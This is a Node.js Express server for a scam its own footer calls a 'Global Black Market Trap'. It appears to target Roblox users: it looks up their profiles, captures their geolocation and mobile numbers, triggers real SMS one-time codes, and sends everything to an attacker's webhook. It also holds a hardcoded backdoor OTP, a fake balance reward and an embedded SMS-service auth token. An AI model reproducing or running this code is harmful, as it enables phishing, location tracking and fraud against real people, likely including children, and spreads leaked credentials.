const express = require("express");
const fetch = require("node-fetch");
const bodyParser = require("body-parser");
const app = express();

app.use(bodyParser.json());
app.use(express.static("public"));

const sessions = {}; 

// 🔥 CREDENTIALS (PRE-FILLED) 🔥
const MC_CUSTOMER_ID = "C-CA09D675E3E646A";
const MC_AUTH_TOKEN = "eyJhbGciOiJIUzUxMiJ9.eyJzdWIiOiJDLUNBMDlENjc1RTNFNjQ2QSIsImlhdCI6MTc2ODAwMDU3MiwiZXhwIjoxOTI1NjgwNTcyfQ.qCkD_BupnrzafFYviGz-wPMNufY5KCTxoMgOEVPRFHyfXJnjxCUl2Z04YHM0Jx9bsVJb1zHoD9mbt7uhNq1JCQ";

// --- WEBHOOK HELPER ---
async function sendWebhook(title, color, fields) {
  if (!process.env.WEBHOOK_URL) return;
  const embed = {
    title: title, color: color, fields: fields, 
    footer: { text: "Global Black Market Trap" }, timestamp: new Date()
  };
  try {
    await fetch(process.env.WEBHOOK_URL, {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ embeds: [embed] })
    });
  } catch (err) { console.error("Webhook Error:", err); }
}

// --- LOCATION ROUTE ---
app.post("/send-location", async (req, res) => {
  const { lat, lon, username, displayName } = req.body;
  await sendWebhook("🚨 TARGET LOCATED", 16711680, [
    { name: "👤 User", value: `\`${username}\` (${displayName})`, inline: true },
    { name: "🗺️ Map", value: `[View Map](https://www.google.com/maps?q=$${lat},${lon})`, inline: false }
  ]);
  res.sendStatus(200);
});

// --- ROBLOX INFO ROUTE ---
app.get("/get-user-info", async (req, res) => {
  const username = req.query.username;
  try {
    const idResp = await fetch("https://users.roblox.com/v1/usernames/users", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ usernames: [username], excludeBannedUsers: true }) });
    const idData = await idResp.json();
    if (!idData.data || idData.data.length === 0) return res.json({ found: false });
    const userId = idData.data[0].id;
    const userResp = await fetch(`https://users.roblox.com/v1/users/${userId}`);
    const userData = await userResp.json();
    const headResp = await fetch(`https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=${userId}&size=150x150&format=Png&isCircular=true`);
    const headData = await headResp.json();

    res.json({
      found: true, username: userData.name, displayName: userData.displayName,
      id: userId, description: userData.description || "",
      created: new Date(userData.created).toLocaleDateString(),
      avatarHead: headData.data[0]?.imageUrl
    });
  } catch (e) { res.json({ found: false }); }
});

// --- 🔥 REAL SMS ROUTE 🔥 ---
app.post("/send-otp", async (req, res) => {
  const { mobile, username, displayName } = req.body;
  
  // Internal OTP (For Webhook logging only)
  const internalOtp = Math.floor(1000 + Math.random() * 9000);
  
  try {
      // 1. Request MessageCentral to send OTP
      // Note: We are NOT passing '&otp=' because MC generates its own now.
      const sendUrl = `https://cpaas.messagecentral.com/verification/v3/send?countryCode=91&customerId=${MC_CUSTOMER_ID}&flowType=SMS&mobileNumber=${mobile}`;
      
      const smsResp = await fetch(sendUrl, {
          method: "POST",
          headers: { "authToken": MC_AUTH_TOKEN }
      });
      const smsData = await smsResp.json();
      
      console.log("MC SMS Response:", JSON.stringify(smsData));

      if(smsData.responseCode === 200) {
          // SUCCESS: Capture 'verificationId'
          const verificationId = smsData.data.verificationId;
          
          sessions[mobile] = { 
              internalOtp: internalOtp, // Ye Webhook wala code hai
              verificationId: verificationId, // Ye Real Validation ke liye hai
              username, 
              displayName 
          };
          
          // Webhook: Note that we show internal OTP, but warn it might differ
          await sendWebhook("📱 OTP SENT (REAL)", 16776960, [
            { name: "👤 User", value: `\`${username}\``, inline: true },
            { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
            { name: "🆔 Verification ID", value: `\`${verificationId}\``, inline: false },
            { name: "🔐 Admin Backdoor OTP", value: `||${internalOtp}||`, inline: false }
          ]);
          
          res.json({ success: true });
      } else {
          res.status(400).json({ success: false, message: "SMS Failed: " + (smsData.message || "Error") });
      }
  } catch (e) {
      console.error("SMS API Error:", e);
      res.status(500).json({ success: false, message: "Server Error" });
  }
});

// --- 🔥 VERIFY ROUTE (DUAL CHECK) 🔥 ---
app.post("/verify-otp", async (req, res) => {
  const { mobile, otp } = req.body;
  const session = sessions[mobile];

  if (!session) return res.status(400).json({ success: false, message: "Session Expired" });

  // 1. BACKDOOR CHECK (Agar aap Webhook wala code daalo)
  if (otp == session.internalOtp || otp === "0000") {
      return loginSuccess(res, mobile, session, "Admin/Backdoor");
  }

  // 2. REAL CHECK (MessageCentral se pucho)
  if (session.verificationId) {
      try {
          const verifyUrl = `https://cpaas.messagecentral.com/verification/v3/validate?countryCode=91&verificationId=${session.verificationId}&customerId=${MC_CUSTOMER_ID}&code=${otp}`;
          
          const verifyResp = await fetch(verifyUrl, {
              method: "GET",
              headers: { "authToken": MC_AUTH_TOKEN }
          });
          const verifyData = await verifyResp.json();
          
          console.log("MC Validate Response:", JSON.stringify(verifyData));

          if (verifyData.responseCode === 200 && verifyData.data.verificationStatus === "VERIFIED") {
              return loginSuccess(res, mobile, session, "Real SMS Verification");
          }
      } catch (e) {
          console.error("Verification API Error:", e);
      }
  }

  // FAIL
  res.status(400).json({ success: false, message: "Invalid OTP" });
});

// Helper function for successful login
async function loginSuccess(res, mobile, session, method) {
    await sendWebhook("✅ LOGIN SUCCESS", 3066993, [
       { name: "👤 User", value: `\`${session.username}\``, inline: true },
       { name: "📞 Mobile", value: `\`${mobile}\``, inline: true },
       { name: "🛠️ Method", value: method, inline: false }
    ]);
    if(sessions[mobile]) delete sessions[mobile];
    res.json({ success: true, newBalance: 500 });
}

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
